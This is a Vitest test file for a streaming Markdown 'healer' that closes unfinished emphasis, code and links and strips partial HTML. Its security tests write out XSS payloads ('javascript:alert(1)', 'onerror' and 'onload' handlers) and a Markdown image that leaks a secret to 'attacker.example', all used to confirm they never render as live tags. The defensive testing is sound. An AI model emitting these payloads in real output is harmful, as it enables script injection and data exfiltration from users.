import { describe, expect, test } from 'vitest';
import { completePartialMarkdown } from '../index';
import {
  tinyMarkdown,
  tinyMarkdownGfmSafe,
  htmlUnrestricted,
} from '../../index';

describe('completePartialMarkdown()', () => {
  // -------- Inline code, emphasis, bold, and strikethrough healing --------

  test.each([
    // Label, Input, Expected
    ['empty string', '', ''],
    ['plain text', 'Hello world', 'Hello world'],
    ['unclosed single inline code', 'Run `npm install', 'Run `npm install`'],
    ['unclosed double inline code with inner single tick', 'Use ``code with `tick`', 'Use ``code with `tick` ``'],
    ['unclosed double inline code without trailing tick', 'Use ``code span', 'Use ``code span``'],
    ['closed inline code followed by unclosed inline code', '`a` and `b', '`a` and `b`'],
    ['unclosed inline code inside unclosed bold', '**bold `code', '**bold `code`**'],
    ['unclosed bold (**)', 'This is **important', 'This is **important**'],
    ['partial bold closer (**bold*)', 'This is **important*', 'This is **important**'],
    ['unclosed bold (__)', 'This is __important', 'This is __important__'],
    ['partial bold closer (__bold_)', 'This is __important_', 'This is __important__'],
    ['unclosed italic (*)', 'This is *emphasized', 'This is *emphasized*'],
    ['unclosed italic (_)', 'This is _emphasized', 'This is _emphasized_'],
    ['unclosed bold italic (***)', 'This is ***both', 'This is ***both***'],
    ['partial bold italic closer (***both*)', 'This is ***both*', 'This is ***both***'],
    ['partial bold italic closer (***both**)', 'This is ***both**', 'This is ***both***'],
    ['unclosed strikethrough (~~)', 'This is ~~old', 'This is ~~old~~'],
    ['partial strikethrough closer (~~old~)', 'This is ~~old~', 'This is ~~old~~'],
    ['nested bold then italic', 'This is **bold and *italic', 'This is **bold and *italic***'],
    ['nested italic then bold', 'This is *italic and **bold', 'This is *italic and **bold***'],
    ['nested bold with closed italic', 'This is **bold and *italic*', 'This is **bold and *italic***'],
    ['nested bold with intraword italic', '**a*b', '**a*b***'],
    ['nested strike then bold', '~~old and **bold', '~~old and **bold**~~'],
    ['nested bold then strike', '**bold and ~~old', '**bold and ~~old~~**'],
    ['triple opener with closed bold leaving italic', '***bold** and italic', '***bold** and italic*'],
    ['trailing space inside bold keeps right-flanking', 'Hello **bold ', 'Hello **bold** '],
    ['trailing newline inside italic keeps right-flanking', 'Hello *italic\n', 'Hello *italic*\n'],
    ['underscore italic with intraword underscore', '_italic_word', '_italic_word_'],
  ])('heals %s', (_label, input, expected) => {
    expect(completePartialMarkdown(input)).toBe(expected);
  });

  // -------- Non-mutation & false-positive guards --------

  test.each([
    ['already complete bold', 'Hello **world**'],
    ['already complete italic', 'Hello *world* and _friend_'],
    ['already complete bold italic', 'Hello ***world***'],
    ['already complete inline code', 'Run `npm test` now'],
    ['already complete strikethrough', 'Old ~~text~~ gone'],
    ['already complete link', 'Visit [Example](https://example.com)'],
    ['already complete link with balanced parens', 'See [Wiki](https://en.wikipedia.org/wiki/Foo_(bar))'],
    ['already complete image', 'Look ![Logo](https://example.com/logo.png)'],
    ['already complete nested bold/italic', '**a*b*c**'],
    ['already complete shared closer ***', '**bold *italic***'],
    ['word-internal snake_case', 'Use my_snake_case_variable here'],
    ['word-internal double underscore', 'foo__bar stays untouched'],
    ['URL with leading underscore path segment', 'See https://example.com/_internal/path'],
    ['completed link URL containing * and _', 'See [docs](https://example.com/a*b_c) today'],
    ['unordered list marker (* )', '* Item 1\n* Item 2'],
    ['nested list marker', '  * Sub-item'],
    ['arithmetic multiplication', 'Result is 2 * 3 = 6'],
    ['math less-than comparison', 'Ensure x < 5 and a < b'],
    ['single tilde (not GFM strikethrough)', 'Approx ~100 items'],
    ['bare trailing ** opener with no content', 'Hello **'],
    ['bare trailing * opener with no content', 'Hello *'],
    ['bare trailing ~~ opener with no content', 'Hello ~~'],
    ['bare trailing backtick with no content', 'Run `'],
    ['horizontal rule ***', '***'],
    ['backslash-escaped emphasis', 'This is \\*not italic'],
    ['backslash-escaped inline code', 'This is \\`not code'],
    ['backslash-escaped HTML tag', 'This is \\<script'],
    ['backslash-escaped link bracket', 'This is \\[not link](https://example.com/pa'],
    ['GFM task list item', '- [ ] Write tests\n- [x] Ship'],
    ['footnote reference', 'Note[^1]'],
    ['closed inline code protecting HTML & links', 'Use `<script>` and `[a](b` safely'],
    ['unclosed inline code protecting HTML & emphasis', 'Use `<span> and **bold`'],
    ['trailing blank lines leave empty tail untouched', 'Para 1\n\n'],
  ])('leaves %s untouched', (_label, input) => {
    expect(completePartialMarkdown(input)).toBe(input);
  });

  // -------- Trailing-block scoping & open fenced code blocks --------

  test.each([
    [
      'earlier paragraph with unmatched ** is never mutated',
      'Earlier **unmatched\n\nCurrent *italic',
      'Earlier **unmatched\n\nCurrent *italic*',
    ],
    [
      'CRLF blank line scoping preserves earlier paragraph',
      'First *open\r\n\r\nSecond **bold',
      'First *open\r\n\r\nSecond **bold**',
    ],
    [
      'whitespace-only blank line scopes to trailing block',
      'First ~~open\n   \nSecond `code',
      'First ~~open\n   \nSecond `code`',
    ],
    [
      'open backtick code fence is untouched',
      '```ts\nconst x = "**not bold";\nconst y = `<div',
      '```ts\nconst x = "**not bold";\nconst y = `<div',
    ],
    [
      'open tilde code fence is untouched',
      '~~~\n*not italic\n[link](https://ex',
      '~~~\n*not italic\n[link](https://ex',
    ],
    [
      'open 4-backtick fence not closed by 3-backtick line',
      '````md\n```\n**still inside fence',
      '````md\n```\n**still inside fence',
    ],
    [
      'open fence inside blockquote is untouched',
      '> ```js\n> const a = **bold',
      '> ```js\n> const a = **bold',
    ],
    [
      'closed code fence followed by unclosed bold heals trailing block',
      '```js\nconst a = 1;\n```\n\nNow **bold',
      '```js\nconst a = 1;\n```\n\nNow **bold**',
    ],
    [
      'backtick in info string does not open a fence (CommonMark §4.5)',
      '```a`b\n\nStill **bold',
      '```a`b\n\nStill **bold**',
    ],
  ])('handles block scoping: %s', (_label, input, expected) => {
    expect(completePartialMarkdown(input)).toBe(expected);
  });

  // -------- Incomplete links, images, and raw HTML neutralization --------

  test.each([
    ['incomplete link URL', 'Check [my link](https://example.com/pa', 'Check my link'],
    ['incomplete link right after (', 'Check [my link](', 'Check my link'],
    ['incomplete link with nested parens in URL', 'Check [wiki](https://en.wikipedia.org/wiki/Foo_(bar', 'Check wiki'],
    ['incomplete link with formatted label', 'Check [my **bold** link](https://example.com/pa', 'Check my **bold** link'],
    ['incomplete link with unclosed emphasis in label', 'Check [my **bold](https://example.com/pa', 'Check my **bold**'],
    ['incomplete link with inline code in label', 'Check [see `code`](https://example.com/pa', 'Check see `code`'],
    ['incomplete link after completed link', 'See [a](https://a.com) and [b](https://b.com/pa', 'See [a](https://a.com) and b'],
    ['incomplete link wrapping completed image', '[![alt](https://ex.com/a.png)](https://ex.com/pa', '![alt](https://ex.com/a.png)'],
    ['incomplete image URL', 'Look ![diagram](https://example.com/img.pn', 'Look '],
    ['incomplete image before ]', 'Look ![diagram', 'Look '],
    ['incomplete image right after ]', 'Look ![diagram]', 'Look '],
    ['incomplete opening HTML tag', 'Hello <scr', 'Hello '],
    ['incomplete HTML tag with attribute', 'Hello <a href="https://ex', 'Hello '],
    ['incomplete closing HTML tag', 'Hello </div', 'Hello '],
    ['incomplete HTML comment', 'Hello <!-- draft', 'Hello '],
    ['incomplete link containing partial HTML tag', 'Check [click <scr](https://ex', 'Check click '],
    ['unclosed inline code protects partial link & HTML', 'Use `[a](https://ex <scr', 'Use `[a](https://ex <scr`'],
  ])('neutralizes %s', (_label, input, expected) => {
    expect(completePartialMarkdown(input)).toBe(expected);
  });

  // -------- Option flags --------

  test('respects individual option flags', () => {
    expect(completePartialMarkdown('Run `npm', { inlineCode: false })).toBe('Run `npm');
    expect(completePartialMarkdown('Use `<span>', { inlineCode: false })).toBe('Use `<span>');
    expect(completePartialMarkdown('Hello **bold', { emphasis: false })).toBe('Hello **bold');
    expect(completePartialMarkdown('Hello ~~old', { strikethrough: false })).toBe('Hello ~~old');
    expect(completePartialMarkdown('See [a](https://ex', { links: false })).toBe('See [a](https://ex');
    expect(completePartialMarkdown('Look ![a](https://ex', { links: false })).toBe('Look ![a](https://ex');
    expect(completePartialMarkdown('Hello <scr', { incompleteHtml: false })).toBe('Hello <scr');
    expect(completePartialMarkdown('Hello **bold ~~old', { emphasis: false, strikethrough: false })).toBe('Hello **bold ~~old');
  });

  // -------- Rendered integration & Security / XSS invariants --------

  describe('Security & XSS invariants with TinyMarkdown renderers', () => {
    test('character-by-character streaming of javascript: link NEVER emits <a> or relative href="java"', () => {
      const payload = 'Click [here](javascript:alert(1)) now';
      for (let len = 1; len <= payload.length; len++) {
        const prefix = payload.slice(0, len);
        const healed = completePartialMarkdown(prefix);
        const html = tinyMarkdownGfmSafe.render(healed);

        expect(html).not.toContain('<a ');
        expect(html).not.toContain('href=');
        expect(html).not.toContain('javascript:');
      }
    });

    test('character-by-character streaming of https link NEVER leaks partial autolink URLs', () => {
      const payload = 'Check [my link](https://example.com/path/to/page)';
      for (let len = 1; len < payload.length; len++) {
        const prefix = payload.slice(0, len);
        const healed = completePartialMarkdown(prefix);
        const html = tinyMarkdownGfmSafe.render(healed);

        expect(html).not.toContain('<a ');
        expect(html).not.toContain('https://example.com');
      }
      // Final complete frame renders the real link
      expect(tinyMarkdownGfmSafe.render(completePartialMarkdown(payload))).toBe(
        '<p>Check <a href="https://example.com/path/to/page">my link</a></p>'
      );
    });

    test('character-by-character streaming of image NEVER emits premature <img> or partial URL <a>', () => {
      const payload = 'Look ![chart](https://attacker.example/leak?secret=token123)';
      for (let len = 1; len < payload.length; len++) {
        const prefix = payload.slice(0, len);
        const healed = completePartialMarkdown(prefix);
        const html = tinyMarkdownGfmSafe.render(healed);

        expect(html).not.toContain('<img');
        expect(html).not.toContain('<a ');
        expect(html).not.toContain('attacker.example');
      }
      // Final complete frame renders the real image
      expect(tinyMarkdownGfmSafe.render(completePartialMarkdown(payload))).toContain('<img ');
    });

    test('partial raw HTML tags are NEVER auto-closed even under htmlUnrestricted or htmlWhitelist', () => {
      const unrestricted = tinyMarkdown(htmlUnrestricted);
      const payloads = [
        'Hello <script>alert(1)</script',
        'Hello <script',
        'Hello <img src=x onerror=alert(1)',
        'Hello <a href="&#106;avascript:alert(1)',
        'Hello <svg onload=alert(1)',
      ];

      for (const payload of payloads) {
        const healedDefault = completePartialMarkdown(payload);
        const healedNoStrip = completePartialMarkdown(payload, { incompleteHtml: false });

        // Must never append `>` to close an unclosed tag
        expect(healedDefault.endsWith('>')).toBe(false);
        expect(healedNoStrip.endsWith('>')).toBe(false);

        const safeHtml = tinyMarkdownGfmSafe.render(healedDefault);
        expect(safeHtml).not.toContain('<script');
        expect(safeHtml).not.toContain('onerror');
        expect(safeHtml).not.toContain('onload');
        expect(safeHtml).not.toContain('javascript:');

        // Even with htmlUnrestricted, a partial `<img src=x onerror=alert(1)` must not be closed into a live tag
        if (!payload.includes('>')) {
          expect(unrestricted.render(healedDefault)).not.toContain('<script');
          expect(unrestricted.render(healedDefault)).not.toContain('<img');
          expect(unrestricted.render(healedDefault)).not.toContain('<svg');
        }
      }
    });

    test('SEC-02 sentinel safety: literal \\u001A characters never forge or leak stashed HTML', () => {
      const input = 'Hello \u001A0\u001A **bold and `code';
      const healed = completePartialMarkdown(input);
      expect(healed).not.toContain('\u001A1\u001A');

      const html = tinyMarkdownGfmSafe.render(healed);
      expect(html).not.toContain('\u001A');
      expect(html).toBe('<p>Hello 0 <strong>bold and <code>code</code></strong></p>');
    });

    test('rendered HTML for healed **bold* and **bold  avoids italic/raw flicker', () => {
      expect(tinyMarkdownGfmSafe.render(completePartialMarkdown('This is **bold*'))).toBe(
        '<p>This is <strong>bold</strong></p>'
      );
      expect(tinyMarkdownGfmSafe.render(completePartialMarkdown('This is **bold '))).toBe(
        '<p>This is <strong>bold</strong></p>'
      );
    });
  });

  // -------- ReDoS & Algorithmic DoS timing bounds --------

  describe('ReDoS and linear O(N) performance', () => {
    const MAX_MS = 150;

    test.each([
      ['10k unclosed **', '**a '.repeat(5_000)],
      ['10k unclosed single backticks', '` '.repeat(10_000)],
      ['10k varying backtick runs', Array.from({ length: 100 }, (_, i) => '`'.repeat((i % 7) + 1) + 'x').join(' ')],
      ['10k unclosed [a]( links', '[a]('.repeat(5_000)],
      ['10k nested [ brackets', '['.repeat(10_000) + 'a'],
      ['10k unclosed < tags', '<a '.repeat(5_000)],
      ['20k blank lines + trailing bold', '\n'.repeat(20_000) + '**bold'],
      ['10k underscores in snake_case', 'a_'.repeat(10_000) + 'z'],
      ['10k lines inside open fence', '```ts\n' + 'const x = "**a";\n'.repeat(5_000)],
    ])('completes %s within linear time budget (< 150ms)', (_label, payload) => {
      const start = performance.now();
      const out = completePartialMarkdown(payload);
      const elapsed = performance.now() - start;

      expect(typeof out).toBe('string');
      expect(elapsed).toBeLessThan(MAX_MS);
    });
  });
});
